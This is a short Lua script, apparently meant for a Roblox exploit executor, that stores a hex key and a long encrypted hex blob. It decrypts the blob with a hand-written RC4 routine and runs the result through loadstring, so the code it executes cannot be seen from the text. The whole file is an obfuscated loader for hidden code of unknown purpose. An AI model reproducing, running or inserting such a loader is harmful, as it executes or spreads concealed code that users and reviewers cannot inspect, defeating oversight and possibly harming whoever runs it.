--[[ ⚓ El Capitan on top ]]
local k="efe3c4807eea2375a466953c5e5810b370042a346ca7cd01f40a19d97e3917fd"
local d="04fb63d7af5b137737dbae287f63b341a01ee94da54a67093d3cc540543bf11b8c45b9b2662866d80b11ce6299018c663ef6b70b62303ab6883acdc76398208cb33706aaa68cb7512b586328b3b7559bb5f244dd4dbe295db1db736610700ce44b18f1f7f103bd947efbc6b45dfd68c7688bcd1b2ffaf30914281d64f8b161f30818b315896186904930b35d224f060a79b4720e9dc62efdccff22ddb1fad19702cadf7a57950ad21df934d1136ba607254c8dfecfadeaba2498b6e740843ae732cd13b5530178044e98ff596922da4cc8f6bef756c673af308a4e7d921d12beacdee87f6badcfca3887bf10060ce849930d34c070408cfcff153913e9230dfc1cab29a3070c95d7ec687d2ecbf7f46ef34241e5c33cf13319717f435176291eb063588f83f8cf8521e57dc80e30a24a7fbe75fd261850512420cc93b4f340c14ddbb7a39af9a46762a054d32e41e82cb8da3ba31fd426c7b3554a3df8cb97786aee27d3c3ab4b793b2f4ea36c20689f5b4e3d36397e5a2c17e7927984f10791edb25ee71e520bc5ff9c6e9369ba950070f0143649bb843585ee0a416fde015dc08f7bf001d0c3e78e1d91deb5120d59cd64072a15fbfbe8fd31f7b9f1ab5c8d6db86770744b9be74c9c2376d105640abad999de22c9b2f3455d3beab714722aade7262d629b7b"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
